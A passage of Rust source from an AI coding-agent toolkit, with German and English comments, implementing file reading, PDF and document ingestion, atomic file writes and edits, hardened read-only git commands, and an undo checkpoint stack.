        // Tisch und es kam die ganze Datei.
        let Some(start) = von.or(bis.map(|_| 1)) else {
            let hinweis = self.vermerke_lesen(path, &voll);
            return Ok(format!("{voll}{hinweis}"));
        };
        let start = start.max(1);
        let ende = bis.unwrap_or(usize::MAX).max(start);
        // A file of short lines could otherwise allocate millions of slices.
        let line_count = voll.lines().count();
        let ende = ende.min(line_count);
        let bereich = format!("{path}:{start}-{ende}");
        if start > line_count {
            let hinweis = self.vermerke_lesen(&bereich, &voll);
            return Ok(format!(
                "(Datei hat nur {} Zeilen, ab {start} kommt nichts mehr){hinweis}",
                line_count
            ));
        }
        use std::fmt::Write;
        let mut output = String::new();
        for (i, line) in voll.lines().enumerate().take(ende).skip(start - 1) {
            writeln!(output, "{:>6}\t{line}", i + 1).unwrap();
            if output.len() as u64 > READ_FILE_MAX_BYTES {
                return Err("Numbered output exceeds 8 MiB. Request fewer lines.".into());
            }
        }
        let hinweis = self.vermerke_lesen(&bereich, &voll);
        write!(output, "(Zeilen {start}–{ende} von {line_count}){hinweis}").unwrap();
        Ok(output)
    }

    /// Merkt sich, dass `path` mit diesem Inhalt gelesen wurde, und meldet
    /// zurück, ob das eine unveränderte Wiederholung war.
    fn vermerke_lesen(&self, path: &str, inhalt: &str) -> String {
        let fingerabdruck = (
            inhalt.len(),
            inhalt
                .as_bytes()
                .iter()
                .fold(0u64, |a, b| a.wrapping_mul(31).wrapping_add(u64::from(*b))),
        );
        let mut gelesen = self.gelesen.lock().expect("Lese-Gedächtnis nicht poisoned");
        match gelesen.insert(path.to_string(), fingerabdruck) {
            Some(vorher) if vorher == fingerabdruck => {
                "\n(HINWEIS: Diese Datei hast du in diesem Lauf bereits gelesen, sie ist \
                 seither unverändert. Steht sie noch weiter oben in deinem Kontext, \
                 lies dort nach, statt sie erneut anzufordern.)"
                    .to_string()
            }
            _ => String::new(),
        }
    }

    /// Extrahiert den reinen Text aus einer PDF in der Sandbox (Feature `pdf`).
    /// `read_file` liefert bei PDFs nur binären Müll — dieses Tool dekodiert die
    /// Text-Ebene (z. B. für den Accounts-Payable-Workflow). Ein gescanntes Bild-PDF
    /// ohne Text-Ebene ergibt entsprechend leeren Text (kein OCR).
    #[cfg(feature = "pdf")]
    pub fn read_pdf(&self, path: &str) -> Result<String, String> {
        let p = self.safe_read(path)?;
        // Fehler agenten-freundlich als "ERROR: …"-Ergebnis (kein harter Tool-Fehler).
        Ok(extract_pdf_text(&p).unwrap_or_else(|e| format!("ERROR: {e}")))
    }

    /// Zerlegt ein Dokument (PDF, Markdown, Text) in Abschnitte und legt sie als
    /// Verzeichnis ab — siehe [`crate::documents`]. Ohne `out` landet es unter
    /// `.agentkit/docs/<name der quelle>`.
    ///
    /// Wiederholbar: Weil die Zerlegung deterministisch ist, wird das Bundle im
    /// Speicher gerendert und mit dem Ziel verglichen. Gleich → nichts zu tun.
    /// Ein Bundle DERSELBEN Quelle mit anderem Inhalt → die Quelle hat sich
    /// geändert; seine Bundle-Dateien (`index.md`, `NNN-<titel>.md`, sonst
    /// nichts) werden entfernt und neu geschrieben — liegengebliebene alte
    /// Abschnitte neben neuen ergäben ein Dokument, das es nie gab, und ohne
    /// Ersetzen antwortete der Agent still aus der alten Fassung. Dieses
    /// Löschen ohne Freigabe trifft nur Dateien, die dieses Tool selbst
    /// abgeleitet hat und aus der Quelle jederzeit wieder entstehen. Jedes
    /// andere nicht leere Ziel bleibt unangetastet und ist ein Fehler.
    ///
    /// Bewusst ohne Checkpoints: ein Dokument sind schnell hunderte Dateien, und
    /// der Stapel für `/undo` verlöre darüber die Änderungen, für die er da ist.
    pub fn doc_ingest(&self, path: &str, out: Option<&str>) -> Result<String, String> {
        use crate::documents::{
            bundle_state, limit_sections, normalize_source, occupied_name, render_bundle,
            replace_bundle_files, slug, split_markdown, write_bundle_files, BundleState,
        };
        let quelle = self.safe_read(path)?;
        let stamm = quelle.file_stem().and_then(|s| s.to_str()).unwrap_or("");
        let ziel_rel = match out.map(str::trim).filter(|o| !o.is_empty()) {
            Some(o) => o.trim_end_matches('/').to_string(),
            None => format!(".agentkit/docs/{}", slug(stamm)),
        };
        let ziel = self.safe_write(&ziel_rel)?;
        if self.liegt_in_git_dir(&ziel) {
            return Ok(git_dir_hinweis(&ziel_rel));
        }
        let ist_pdf = quelle
            .extension()
            .is_some_and(|e| e.eq_ignore_ascii_case("pdf"));
        let abschnitte = if ist_pdf {
            match pdf_sections(&quelle) {
                Ok(a) => a,
                Err(e) => return Ok(format!("ERROR: {e}")),
            }
        } else {
            let bytes = std::fs::read(&quelle).map_err(|e| e.to_string())?;
            if bytes.contains(&0) {
                return Ok(format!(
                    "ERROR: {path} ist kein Textformat. doc_ingest liest PDF, Markdown und Text."
                ));
            }
            // Replacement characters would stand in quotes and evidence.
            let Ok(text) = String::from_utf8(bytes) else {
                return Ok(invalid_utf8(path));
            };
            split_markdown(&text)
        };
        if abschnitte.is_empty() {
            return Ok(format!("ERROR: {path} enthält keinen Text."));
        }
        let abschnitte = limit_sections(abschnitte);
        // Die Quelle relativ zum Workspace — das Modell nennt dieselbe Datei
        // mal absolut, mal relativ, und beides muss als dieselbe Quelle gelten.
        // Außerhalb (eine `--allow-read`-Wurzel) bleibt es beim Pfad, wie er kam.
        // Verglichen wird der KANONISCHE Pfad: der Workspace ist kanonisiert,
        // ein absolut genannter Pfad nicht — über einen Symlink auf den
        // Workspace oder einen Windows-Kurznamen (`RUNNER~1`) gälte dieselbe
        // Datei sonst als außerhalb und ihr Bundle als fremd.
        let quelle_real = kanonisch(&quelle).unwrap_or_else(|| quelle.clone());
        let quelle_name = if quelle_real.starts_with(&self.inner.workspace) {
            rel_str(&quelle_real, &self.inner.workspace)
        } else {
            normalize_source(path)
        };
        let dateien = render_bundle(&quelle_name, &abschnitte);
        let n = abschnitte.len();
        let lesen = format!(
            "Die Gliederung steht in {ziel_rel}/index.md — lies sie zuerst (oder such mit grep), \
             dann die betroffenen Abschnitte mit read_file. {FUNDSTELLE}"
        );
        match bundle_state(&ziel, &quelle_name, &dateien).map_err(|e| e.to_string())? {
            BundleState::Foreign => Ok(format!(
                "ERROR: {ziel_rel} existiert bereits, ist nicht leer und enthält kein Bundle von \
                 {path}. Wähle mit 'out' ein anderes Verzeichnis."
            )),
            BundleState::Unchanged => Ok(format!(
                "{path} ist bereits zerlegt und unverändert: {n} Abschnitt(e) unter \
                 {ziel_rel}/. {lesen}"
            )),
            BundleState::Stale => {
                // Before anything is removed, so the old sections stay as well.
                if let Some(name) = occupied_name(&ziel, &dateien) {
                    return Ok(format!(
                        "ERROR: {ziel_rel}/{name} is not part of the sections of {path}, but a \
                         new section needs this name. Nothing was changed. Choose another \
                         directory with 'out'."
                    ));
                }
                replace_bundle_files(&ziel, &dateien).map_err(|e| e.to_string())?;
                Ok(format!(
                    "{path} hat sich geändert und liegt jetzt neu in {n} Abschnitt(en) unter \
                     {ziel_rel}/. Was du früher aus diesem Verzeichnis gelesen hast, gilt nicht \
                     mehr — Abschnitte und ihre Nummern können sich verschoben haben. {lesen}"
                ))
            }
            BundleState::Empty => {
                write_bundle_files(&ziel, &dateien).map_err(|e| e.to_string())?;
                Ok(format!(
                    "{path} liegt in {n} Abschnitt(en) unter {ziel_rel}/. {lesen}"
                ))
            }
        }
    }

    /// See the field `writing`. The lock guards no data of its own, so one left
    /// behind by a panic is as good as new.
    fn lock_writing(&self) -> std::sync::MutexGuard<'_, ()> {
        self.writing.lock().unwrap_or_else(|e| e.into_inner())
    }

    pub fn write_file(&self, path: &str, content: &str) -> Result<String, String> {
        let writing = self.lock_writing();
        let p = self.safe_write(path)?;
        if self.liegt_in_git_dir(&p) {
            return Ok(git_dir_hinweis(path));
        }
        // Nur BESTEHENDE Dateien sind gesperrt — eine neue anzulegen bleibt
        // erlaubt. Der Unterschied ist gemessen: Im Lauf v3-basis (25
        // SWE-bench-Instanzen) wurden 38 Schreibversuche abgewiesen, und die
        // Namen zeigten, dass der Agent überwiegend seinen EIGENEN
        // Reproduktions-Test anlegen wollte (`test_qdp_case_insensitive.py`).
        // Das ist legitim und kollidiert mit nichts: Der offizielle
        // `test_patch` fasst nur existierende Dateien an. Die Sperre nahm dem
        // Agenten damit die Verifikation weg, statt die Kollision zu
        // verhindern, für die es sie gibt.
        if p.exists() {
            if let Some(muster) = self.ist_geschuetzt(path) {
                return Ok(gesperrt_hinweis(path, &muster));
            }
            // Reading a FIFO for the checkpoint can block, and with it every
            // other edit.
            if !p.is_file() {
                return Err("Expected a regular file.".into());
            }
        }
        let previous = Self::state_before(&p);
        if let Some(parent) = p.parent() {
            std::fs::create_dir_all(parent).map_err(|e| e.to_string())?;
        }
        // Atomar wie `edit_file`: ein direktes `fs::write` kürzt eine bestehende
        // Datei zuerst auf null und ließ sie bei vollem Datenträger oder einem
        // Kill abgeschnitten zurück. Eine NEUE Datei entsteht wie bisher direkt —
        // dort gibt es nichts zu verlieren, und ein (im Workspace) hängender
        // Symlink legt so weiter sein Ziel an, statt selbst ersetzt zu werden.
        if p.exists() {
            crate::config::write_workspace_file(&p, content).map_err(|e| e.to_string())?;
        } else {
            let create = std::fs::OpenOptions::new()
                .write(true)
                .create_new(true)
                .open(&p);
            let written = match create {
                Ok(mut file) => {
                    let written = std::io::Write::write_all(&mut file, content.as_bytes());
                    drop(file);
                    if written.is_err() {
                        // A full disk leaves a cut-off file, and no `/undo`
                        // would remove it.
                        let _ = std::fs::remove_file(&p);
                    }
                    written
                }
                // The dangling symlink, or somebody else was faster.
                Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => {
                    std::fs::write(&p, content)
                }
                Err(e) => Err(e),
            };
            written.map_err(|e| e.to_string())?;
        }
        self.store_checkpoint(path, previous, content);
        // The language server may take seconds; other edits need not wait.
        drop(writing);
        let done = format!(
            "{} Zeichen nach {path} geschrieben.",
            content.chars().count()
        );
        Ok(self.with_diagnostics(done, &p, path, content))
    }

    /// Appends the language server's diagnostics for the file just written
    /// (see [`crate::lsp`]); unchanged without a server for it.
    fn with_diagnostics(&self, mut result: String, file: &Path, shown: &str, text: &str) -> String {
        if let Some(lsp) = &self.lsp {
            let cancel = self.run.cancel();
            let workspace = &self.inner.workspace;
            if let Some(note) = lsp.after_edit(workspace, file, shown, text, cancel.as_ref()) {
                result.push_str(&note);
            }
        }
        result
    }

    pub fn edit_file(&self, path: &str, old: &str, new: &str) -> Result<String, String> {
        self.edit_file_replace(path, old, new, false)
    }

    /// `edit_file` with the choice the tool schema exposes: with `replace_all`
    /// every occurrence of `old` is replaced, otherwise `old` must be unique.
    pub fn edit_file_replace(
        &self,
        path: &str,
        old: &str,
        new: &str,
        replace_all: bool,
    ) -> Result<String, String> {
        let writing = self.lock_writing();
        let p = self.safe_write(path)?;
        if self.liegt_in_git_dir(&p) {
            return Ok(git_dir_hinweis(path));
        }
        if let Some(muster) = self.ist_geschuetzt(path) {
            return Ok(gesperrt_hinweis(path, &muster));
        }
        let Some(text) = read_utf8(&p)? else {
            return Ok(invalid_utf8(path));
        };
        let snippet: String = old.chars().take(50).collect();
        // Das Modell schreibt `\n`; in einer CRLF-Datei fand ein mehrzeiliges
        // `old` deshalb nie etwas, und ein eingesetztes `new` mischte die
        // Zeilenenden. Die Datei gibt den Ton an: `new` bekommt ihre
        // Zeilenenden, `old` wird notfalls damit ein zweites Mal gesucht.
        let crlf = |s: &str| s.replace("\r\n", "\n").replace('\n', "\r\n");
        let (old, new) = if text.contains("\r\n") {
            let old = if text.contains(old) {
                old.to_string()
            } else {
                crlf(old)
            };
            (old, crlf(new))
        } else {
            (old.to_string(), new.to_string())
        };
        let (old, new) = (old.as_str(), new.as_str());
        // An empty `old` matches between every character; replacing "all" of
        // those would scramble the file, so it is not a valid pattern here.
        if replace_all && old.is_empty() {
            return Ok("ERROR: with replace_all, old must not be empty.".to_string());
        }
        let count = text.matches(old).count();
        if count == 0 {
            return Ok(format!("ERROR: '{snippet}…' nicht in {path} gefunden."));
        }
        if count > 1 && !replace_all {
            return Ok(format!(
                "ERROR: '{snippet}…' kommt {count}× vor — bitte eindeutiger machen. \
                 Or pass replace_all=true to replace every occurrence."
            ));
        }
        // A short pattern can expand a small input by several orders of magnitude.
        // Check the normalized byte lengths before allocating or checkpointing.
        let growth = new.len().saturating_sub(old.len()).saturating_mul(count);
        if replace_all && text.len().saturating_add(growth) as u64 > READ_FILE_MAX_BYTES {
            return Ok(format!(
                "ERROR: replace_all would exceed the {READ_FILE_MAX_BYTES}-byte file limit."
            ));
        }
        let edited = text.replace(old, new);
        // Checkpoint the exact input of the edit, without another unbounded read.
        let previous = if text.len() <= CHECKPOINT_MAX_BYTES {
            Vorzustand::Inhalt(text)
        } else {
            Vorzustand::NichtGesichert
        };
        // A direct write could leave a truncated file if the disk fills up.
        crate::config::write_workspace_file(&p, &edited).map_err(|e| e.to_string())?;
        self.store_checkpoint(path, previous, &edited);
        drop(writing);
        let done = if replace_all && count > 1 {
            format!("Replaced {count} occurrences in {path}.")
        } else {
            format!("{path} geändert.")
        };
        Ok(self.with_diagnostics(done, &p, path, &edited))
    }

    /// Runs a **read-only** git command in the workspace. Common base of the
    /// `git_*` tools: arguments are passed structured (never interpreted as a
    /// shell string), and refs/paths that look like options (`-…`) are refused,
    /// so the model cannot smuggle in a writing git option. No approval is
    /// needed, because only reading subcommands are called and
    /// [`hardened_git`] plus [`Self::repository_filters_off`] keep the
    /// repository's own configuration from starting anything. With `--sandbox`
    /// the child has the same write limit as `run_shell`. Errors (no repository,
    /// unknown ref) come back as a soft `ERROR: …` result, so the model can
    /// correct itself.
    fn git(&self, dir: &str, args: &[&str]) -> Result<String, String> {
        Ok(
            match self.git_output(dir, args, self.run.cancel().as_ref())? {
                Ok(text) if text.is_empty() => "(keine Ausgabe)".to_string(),
                Ok(text) => crate::memory::kuerze_mitte(&text, SHELL_OUTPUT_BUDGET),
                Err(error) => error,
            },
        )
    }

    /// [`Self::git`] with the output that [`run_with_timeout`] keeps, also when
    /// it is empty. The inner `Err` is the soft error.
    fn git_output(
        &self,
        dir: &str,
        args: &[&str],
        cancel: Option<&Cancel>,
    ) -> Result<Result<String, String>, String> {
        // `dir`: optionales Unterverzeichnis (Sandbox-geprüft) — das Repo liegt nicht
        // immer im Workspace-Root (z. B. /app/repo bei Workspace /app).
        let repo = if dir.trim().is_empty() {
            self.inner.workspace.clone()
        } else {
            match self.safe(dir) {
                Ok(p) => p,
                Err(e) => return Ok(Err(format!("ERROR: {e}"))),
            }
        };
        if in_bare_repository(&repo) {
            return Ok(Err(
                "ERROR: no work tree here (a bare repository or a Git directory).".to_string(),
            ));
        }
        let filters_off = match self.repository_filters_off(&repo, cancel)? {
            Ok(overrides) => overrides,
            Err(result) => return Ok(Err(result)),
        };
        let mut cmd = self.git_child(&repo)?;
        cmd.args(filters_off).args(args);
        Ok(match run_with_timeout(cmd, GIT_TIMEOUT_SECS, cancel) {
            Ok(RunOutcome::Done(out)) if out.status.success() => {
                Ok(String::from_utf8_lossy(&out.stdout).trim_end().to_string())
            }
            Ok(RunOutcome::Done(out)) => {
                let stderr = String::from_utf8_lossy(&out.stderr);
                let text: String = stderr.trim().chars().take(500).collect();
                Err(format!("ERROR: {text}"))
            }
            Ok(RunOutcome::Timeout) => Err("ERROR: git timed out after 30s.".to_string()),
            Ok(RunOutcome::Cancelled) => Err(CANCELLED_RESULT.to_string()),
            Err(e) => Err(format!("ERROR: git failed: {e}")),
        })
    }

    /// The one way to a git child that runs without approval: [`hardened_git`]
    /// under the write limit of `--sandbox`, without a user configuration the
    /// workspace provides ([`GIT_CONFIG_DIR_VARS`]). The check of the
    /// configuration and the call it clears both come from here, so they see
    /// the same one.
    pub(crate) fn git_child(&self, repo: &Path) -> Result<Command, String> {
        let mut cmd = hardened_git(repo);
        for var in GIT_CONFIG_DIR_VARS {
            let dir = std::env::var_os(var);
            if dir.is_some_and(|dir| provided_by(&self.inner.workspace, Path::new(&dir))) {
                cmd.env_remove(var);
            }
        }
        self.sandbox_shell(&mut cmd)?;
        Ok(cmd)
    }

    /// The output of a Git command that runs without approval, for helpers of
    /// other crates. Only for commands that read no file contents from a work
    /// tree (content filters are not switched off) and change nothing. After a
    /// stop of the run it fails, even if Git would have been fast enough.
    pub fn git_query<S: AsRef<std::ffi::OsStr>>(
        &self,
        dir: &Path,
        args: &[S],
    ) -> Result<Vec<u8>, String> {
        let out = self.git_answer(dir, args)?;
        if out.status.success() {
            return Ok(out.stdout);
        }
        let text = String::from_utf8_lossy(&out.stderr);
        let line = text.lines().find(|l| !l.trim().is_empty());
        Err(crate::one_line(line.unwrap_or("git failed"), 200))
    }

    /// [`CodingTools::git_query`] for callers to whom the exit status of Git
    /// says something. An error means that Git gave no complete answer.
    pub fn git_answer<S: AsRef<std::ffi::OsStr>>(
        &self,
        dir: &Path,
        args: &[S],
    ) -> Result<std::process::Output, String> {
        if in_bare_repository(dir) {
            return Err("no work tree here".to_string());
        }
        let cancel = self.run.cancel();
        if stopped(cancel.as_ref()) {
            return Err("cancelled".to_string());
        }
        let mut cmd = self.git_child(dir)?;
        cmd.args(args);
        // A program reads the output, not a model: the usual cut would only
        // turn away large repositories.
        let (child, lifeline) = spawn_foreground(&mut cmd)?;
        let (secs, cancel) = (GIT_TIMEOUT_SECS, cancel.as_ref());
        let end = end_foreground;
        match supervise_up_to(child, lifeline, secs, cancel, end, GIT_QUERY_BYTES)? {
            RunOutcome::Done(out) if out.stdout.len() > GIT_QUERY_BYTES => {
                Err("the output of git is too large".to_string())
            }
            RunOutcome::Done(out) => Ok(out),
            RunOutcome::Timeout => Err("git timed out after 30s".to_string()),
            RunOutcome::Cancelled => Err("cancelled".to_string()),
        }
    }

    /// `-c` overrides that switch off every content filter driver the
    /// repository's own configuration defines. Drivers that only the user's or
    /// the system's configuration defines (e.g. Git LFS) keep working.
    ///
    /// Driver names are free text, so they have to be listed first. Fails
    /// closed: when the list is not available (`--show-scope` needs Git 2.26)
    /// or a name cannot be overridden, the inner `Err` carries the tool result
    /// and the actual command must not run.
    fn repository_filters_off(
        &self,
        repo: &Path,
        cancel: Option<&Cancel>,
    ) -> Result<Result<Vec<String>, String>, String> {
        let mut cmd = self.git_child(repo)?;
        cmd.args(["config", "--show-scope", "--name-only", "-z"])
            .args(["--get-regexp", r"^filter\."]);
        let out = match run_with_timeout(cmd, GIT_TIMEOUT_SECS, cancel) {
            Ok(RunOutcome::Done(out)) => out,
            Ok(RunOutcome::Timeout) => {
                return Ok(Err("ERROR: git timed out after 30s.".to_string()))
            }
            Ok(RunOutcome::Cancelled) => return Ok(Err(CANCELLED_RESULT.to_string())),
            Err(e) => return Ok(Err(format!("ERROR: git failed: {e}"))),
        };
        Ok(match out.status.code() {
            // Exit 1: no such key.
            Some(1) => Ok(Vec::new()),
            Some(0) if !output_was_cut(&out.stdout) => filter_overrides(&out.stdout),
            _ => Err(format!(
                "ERROR: the repository's configuration could not be checked: {}",
                String::from_utf8_lossy(&out.stderr)
                    .trim()
                    .chars()
                    .take(500)
                    .collect::<String>()
            )),
        })
    }

    /// Lehnt Refs/Pfade ab, die wie git-Optionen aussehen (Options-Injection-Schutz).
    /// Weicher Fehler (`ERROR: …`-Ergebnis), damit das Modell sich selbst korrigiert —
    /// wie beim ungültigen Regex in `grep`.
    fn git_arg(value: &str) -> Result<&str, String> {
        let v = value.trim();
        if v.starts_with('-') {
            return Err(format!("ERROR: ungültiges git-Argument: {v}"));
        }
        Ok(v)
    }

    /// `git status` (short, with the branch line). A submodule shows up when
    /// its commit changed, not for changes inside it: Git would inspect those
    /// with a child that follows the submodule's own configuration.
    pub fn git_status(&self, dir: &str) -> Result<String, String> {
        self.git(
            dir,
            &["status", "--short", "--branch", IGNORE_DIRTY_SUBMODULES],
        )
    }

    /// `git diff [range] [-- path]`, optionally as a `--stat` overview.
    /// Submodules as in [`Self::git_status`].
    pub fn git_diff(
        &self,
        dir: &str,
        range: &str,
        path: &str,
        stat: bool,
    ) -> Result<String, String> {
        let (range, path) = match (Self::git_arg(range), Self::git_arg(path)) {
            (Ok(r), Ok(p)) => (r, p),
            (Err(e), _) | (_, Err(e)) => return Ok(e),
        };
        // A range with a path is only compared inside a repository: Git says
        // first whether there is one, so a missing one is always reported.
        if !range.is_empty() && !path.is_empty() {
            let inside = self.git(dir, &["rev-parse", "--is-inside-work-tree"])?;
            match inside.as_str() {
                "true" => {}
                "false" => return Ok("ERROR: no work tree here.".to_string()),
                _ => return Ok(inside),
            }
        }
        let mut args: Vec<&str> = vec![
            "diff",
            "--no-ext-diff",
            "--no-textconv",
            IGNORE_DIRTY_SUBMODULES,
        ];
        if stat {
            args.push("--stat");
        }
        if !range.is_empty() {
            args.push(range);
        }
        if !path.is_empty() {
            args.push("--");
            args.push(path);
        }
        self.git(dir, &args)
    }

    /// What `git status`, `git diff --cached` and `git diff` say about the
    /// workspace, for the diff view of the TUI. Same rules as for the tools: no
    /// approval is asked, so nothing the repository names may start. The stop
    /// flag of a run does not count: the user looks at the diff, not the agent.
    #[cfg(feature = "tui")]
    pub(crate) fn git_changes(&self) -> Result<[String; 3], String> {
        let diff = [
            "diff",
            "--no-ext-diff",
            "--no-textconv",
            IGNORE_DIRTY_SUBMODULES,
        ];
        let staged = [&diff[..], &["--cached"]].concat();
        Ok([
            self.git_output("", &["status", "--short", IGNORE_DIRTY_SUBMODULES], None)??,
            self.git_output("", &staged, None)??,
            self.git_output("", &diff, None)??,
        ])
    }

    /// `git log --oneline -n <limit> [-- path]`.
    pub fn git_log(&self, dir: &str, limit: usize, path: &str) -> Result<String, String> {
        let path = match Self::git_arg(path) {
            Ok(p) => p,
            Err(e) => return Ok(e),
        };
        let n = limit.clamp(1, 200).to_string();
        let mut args: Vec<&str> = vec!["log", "--oneline", "--no-decorate", "-n", &n];
        if !path.is_empty() {
            args.push("--");
            args.push(path);
        }
        self.git(dir, &args)
    }

    /// `git show <ref>` — Commit-Metadaten + Patch (Default: HEAD).
    pub fn git_show(&self, dir: &str, reference: &str) -> Result<String, String> {
        let reference = match Self::git_arg(reference) {
            Ok(r) => r,
            Err(e) => return Ok(e),
        };
        let r = if reference.is_empty() {
            "HEAD"
        } else {
            reference
        };
        self.git(dir, &["show", "--no-ext-diff", "--no-textconv", r])
    }

    /// What `/undo` restores: the state of a file BEFORE it is overwritten.
    fn state_before(p: &Path) -> Vorzustand {
        match std::fs::metadata(p) {
            Err(_) => Vorzustand::Fehlte,
            Ok(m) if m.len() as usize > CHECKPOINT_MAX_BYTES => Vorzustand::NichtGesichert,
            Ok(_) => match std::fs::read_to_string(p) {
                Ok(text) => Vorzustand::Inhalt(text),
                // Binär oder nicht lesbar: ehrlich als ungesichert vermerken.
                Err(_) => Vorzustand::NichtGesichert,
            },
        }
    }

    /// `after` is the content the edit has written. Call it only once the write
    /// succeeded: the entry of a failed one would block every `/undo` below it,
    /// because its file never gets the content of `after`.
    fn store_checkpoint(&self, path: &str, previous: Vorzustand, after: &str) {
        let mut stack = self.checkpoints.lock().unwrap();
        // Hashing costs a pass over the content; in memory nothing reads it.
        let nachher = stack
            .store
            .is_some()
            .then(|| Fingerprint::of(after.as_bytes()));
        stack.push(Checkpoint {
            pfad: path.to_string(),
            vorher: previous,
            nachher,
        });
    }

    /// Keeps the `/undo` stack in `dir` as well, so a later process that
    /// resumes the same session can still undo these edits. Loads what `dir`
    /// already holds underneath anything this instance recorded so far; the
    /// usual limits apply to the whole stack, and trimming deletes the files.
    ///
    /// Shared by all clones like the stack itself. Returns one warning per
    /// stored file that had to be skipped. `Err` (the stack then stays in
    /// memory) when `dir` lies inside the workspace or an added directory,
    /// cannot be created or read, is locked by another process, belongs to
    /// another workspace, or on a second call.
    ///
    /// `session` is recorded next to the entries, so purge and cleanup can
    /// find them by workspace. The frontends pass [`crate::checkpoint_dir_for`].
    pub fn persist_checkpoints(&self, dir: &Path, session: &Path) -> Result<Vec<String>, String> {
        let mut stack = self.checkpoints.lock().unwrap();
        // A second store would load the first one's files again as duplicates.
        if stack.store.is_some() {
            return Err("the undo stack is already kept on disk".to_string());
        }
        // The entries are copies of edited files; inside a root the agent can
        // read and write they would leak into its context and into commits.
        let ziel = stable_path(dir);
        let mut wurzeln = vec![self.inner.workspace.clone()];
        wurzeln.extend(self.add_dirs());
        if let Some(wurzel) = wurzeln.iter().find(|w| ziel.starts_with(w)) {
            return Err(format!(
                "{} lies inside {}; undo checkpoints are only stored outside the workspace",
                ziel.display(),
                wurzel.display()
            ));
        }
        let (store, loaded, warnings) =
            CheckpointStore::open(&ziel, &self.inner.workspace, session)?;
        let recorded = std::mem::replace(&mut stack.entries, loaded);
        stack.store = Some(store);
        stack.trim();
        for cp in recorded {
            stack.push(cp);
        }
        Ok(warnings)
    }

    /// Wie viele Änderungen sich zurücknehmen lassen.
    pub fn checkpoint_count(&self) -> usize {
        self.checkpoints.lock().unwrap().entries.len()
    }

    /// Die Pfade der rücknehmbaren Änderungen, jüngste zuerst.
    pub fn checkpoint_paths(&self) -> Vec<String> {
        let cps = self.checkpoints.lock().unwrap();
        cps.entries.iter().rev().map(|c| c.pfad.clone()).collect()
    }

    /// Nimmt die jüngste Datei-Änderung zurück. Gibt eine Meldung für den
    /// Menschen zurück, `None` wenn es nichts zurückzunehmen gibt.
    ///
    /// Ein nicht gesicherter Zustand (zu groß, binär) wird NICHT geraten — der
    /// Eintrag verschwindet, aber die Datei bleibt, und das wird gesagt.
    ///
    /// In memory the entry goes even when restoring fails (unchanged
    /// behaviour). Kept on disk, it stays until the restore succeeded, and an
    /// entry whose file changed since the edit is refused, not undone.
    pub fn undo_last(&self) -> Option<String> {
        let _writing = self.lock_writing();
        let mut stack = self.checkpoints.lock().unwrap();
        if stack.store.is_none() {
            let cp = stack.pop()?;
            drop(stack);
            return Some(self.restore(&cp).unwrap_or_else(|e| e));
        }
        let cp = stack.entries.last()?.clone();
        match self.unchanged_since(&cp).and_then(|()| self.restore(&cp)) {
            Ok(meldung) => {
                stack.pop();
                Some(meldung)
            }
            Err(meldung) => Some(meldung),
        }
    }

    /// Takes back every change, newest first, and stops at the first one that
    /// stays (refused or failed); `/undo all` would loop on it otherwise.
    pub fn undo_all(&self) -> Vec<String> {
        let mut meldungen = Vec::new();
        loop {
            let vorher = self.checkpoint_count();
            let Some(meldung) = self.undo_last() else {
                break;
            };
            meldungen.push(meldung);
            if self.checkpoint_count() >= vorher {
                break;
            }
        }
        meldungen
    }

    /// Restores the state before `cp`. `Err` = nothing restored.
    fn restore(&self, cp: &Checkpoint) -> Result<String, String> {
        let Ok(p) = self.safe(&cp.pfad) else {
            return Err(format!("{}: Pfad nicht mehr gültig.", cp.pfad));
        };
        match &cp.vorher {
            Vorzustand::Fehlte => match std::fs::remove_file(&p) {
                Ok(()) => Ok(format!("{} gelöscht (gab es vorher nicht).", cp.pfad)),
                Err(e) => Err(format!("{}: Löschen fehlgeschlagen: {e}", cp.pfad)),
            },
            Vorzustand::Inhalt(text) => match std::fs::write(&p, text) {
                Ok(()) => Ok(format!("{} wiederhergestellt.", cp.pfad)),
                Err(e) => Err(format!("{}: Wiederherstellen fehlgeschlagen: {e}", cp.pfad)),
            },
            Vorzustand::NichtGesichert => Ok(format!(
                "{}: war zu groß oder binär — nicht gesichert, Datei bleibt wie sie ist.",
                cp.pfad
            )),
        }
    }

    /// [`Self::observe_post_hooks`] for the hooks of any tool.
    fn post_observer(&self) -> PostObserver {
        let me = self.clone();
        Arc::new(move || me.observe_post_hooks())
    }

    /// For [`crate::hooks::Hooks::wrap_observed`]: a `post_tool` hook such as a
    /// formatter belongs to the edits it reworks, also when it runs over the
    /// whole project. Notes which files are still as recorded right before
    /// the hooks, and records those that differ afterwards, however the hooks
    /// ended. A file changed by someone else BEFORE the hooks is not noted, so
    /// `/undo` keeps refusing it. Nothing is recorded if a tool that may change
    /// files on its own ([`Self::untracked_changes`]) ran at the same time. A
    /// change by someone outside the agent WHILE the hooks run cannot be told
    /// apart from theirs. Two hooks at the same time that rework the same file
    /// can leave it unrecorded; `/undo` then refuses it.
    fn observe_post_hooks(&self) -> Box<dyn FnOnce()> {
        let Some(noted) = self.note_unchanged_files() else {
            return Box::new(|| {});
        };
        let me = self.clone();
        Box::new(move || me.record_reworked_files(noted))
    }

    /// Notes when a tool runs that may change files without a checkpoint (a
    /// shell command, an MCP tool): what changes meanwhile may be its work and
    /// must not count as a hook's.
    fn untracked_changes(&self) -> ToolTracker {
        /// Also ends when the tool panics.
        struct Running<'a>(&'a Mutex<UndoStack>);
        impl Drop for Running<'_> {
            fn drop(&mut self) {
                let mut stack = self.0.lock().unwrap_or_else(|e| e.into_inner());
                stack.untracked_running -= 1;
            }
        }
        let checkpoints = self.checkpoints.clone();
        Arc::new(move |inner: crate::tools::ToolFn| {
            let checkpoints = checkpoints.clone();
            Arc::new(move |args: Value| {
                {
                    let mut stack = checkpoints.lock().unwrap();
                    stack.untracked_running += 1;
                    stack.untracked_started += 1;
                }
                let _running = Running(&checkpoints);
                inner(args)
            })
        })
    }

    /// `None` without a store: in memory no fingerprint is ever compared; also
    /// while a tool of [`Self::untracked_changes`] runs.
    /// Reads files, so the stack is locked only for a copy of what to compare.
    fn note_unchanged_files(&self) -> Option<NotedFiles> {
        let (epoch, end, untracked_started, recorded) = {
            let stack = self.checkpoints.lock().unwrap();
            stack.store.as_ref()?;
            if stack.untracked_running > 0 {
                return None;
            }
            let recorded: Vec<(usize, String, Option<Fingerprint>)> = stack
                .entries
                .iter()
                .enumerate()
                .map(|(i, cp)| (stack.trimmed + i, cp.pfad.clone(), cp.nachher))
                .collect();
            (stack.epoch, stack.end(), stack.untracked_started, recorded)
        };
        let mut seen = HashSet::new();
        let mut files = Vec::new();
